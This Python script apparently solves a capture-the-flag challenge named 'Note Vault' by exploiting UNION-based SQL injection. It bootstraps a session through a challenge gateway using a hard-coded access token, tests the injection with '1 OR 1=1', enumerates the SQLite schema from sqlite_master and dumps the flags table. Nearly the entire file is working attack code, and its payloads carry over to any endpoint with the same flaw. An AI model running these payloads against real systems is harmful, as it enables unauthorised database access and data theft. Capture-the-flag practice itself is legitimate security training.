import argparse
from urllib.parse import parse_qsl, urlparse

import requests


DEFAULT_GATEWAY = (
    "gateway.sanchoi.iahn.hanoi.vn:30038"
    "?fctftoken=eyJleHAiOjE3NzU4ODE0OTIsInJvdXRlIjoidGVhbS0xMC0xNi1ub3RlLXZhdWx0LTE3NzU4"
    "Nzk2ODMifQ.7AT3nAY4lxFMmbzNnjcf_f662B38YtocxK0uPYljEU4"
)


def log_step(number, title):
    print(f"[STEP {number}] {title}")


def log_info(message):
    print(f"  - {message}")


def parse_gateway(gateway):
    parsed = urlparse("http://" + gateway)
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    token = query.get("fctftoken")
    if not token:
        raise SystemExit("Gateway is missing fctftoken")
    return base_url, token


def bootstrap_gateway(session, base_url, token):
    response = session.get(
        f"{base_url}/?fctftoken={token}",
        allow_redirects=False,
        timeout=10,
    )
    if response.status_code != 302:
        raise SystemExit(
            f"Gateway bootstrap failed: HTTP {response.status_code}\n{response.text}"
        )


def main():
    parser = argparse.ArgumentParser(
        description="Exploit UNION-based SQL injection in Note Vault."
    )
    parser.add_argument(
        "--gateway",
        default=DEFAULT_GATEWAY,
        help="Gateway URL in the form host:port?fctftoken=...",
    )
    args = parser.parse_args()

    log_step(1, "Parse gateway and bootstrap routed session")
    base_url, gateway_token = parse_gateway(args.gateway)
    session = requests.Session()
    session.trust_env = False
    bootstrap_gateway(session, base_url, gateway_token)
    log_info(f"Base URL: {base_url}")
    log_info(f"Gateway cookie set: {session.cookies.get_dict()}")

    log_step(2, "Confirm injectable SQL query")
    test = session.get(f"{base_url}/api/note", params={"id": "1 OR 1=1"}, timeout=10)
    if not test.ok:
        raise SystemExit(f"Injection test failed: HTTP {test.status_code}\n{test.text}")
    log_info(f"Test query response: {test.text}")

    log_step(3, "Enumerate schema with UNION SELECT")
    schema_payload = '0 UNION SELECT name, sql FROM sqlite_master WHERE type="table"'
    schema = session.get(f"{base_url}/api/note", params={"id": schema_payload}, timeout=10)
    if not schema.ok:
        raise SystemExit(f"Schema enumeration failed: HTTP {schema.status_code}\n{schema.text}")
    log_info(f"Schema rows: {schema.text}")

    log_step(4, "Read the flag from the flags table")
    flag_payload = "0 UNION SELECT flag, flag FROM flags"
    flag = session.get(f"{base_url}/api/note", params={"id": flag_payload}, timeout=10)
    if not flag.ok:
        raise SystemExit(f"Flag extraction failed: HTTP {flag.status_code}\n{flag.text}")

    print()
    print("[RESULT]")
    print(flag.text)


if __name__ == "__main__":
    main()
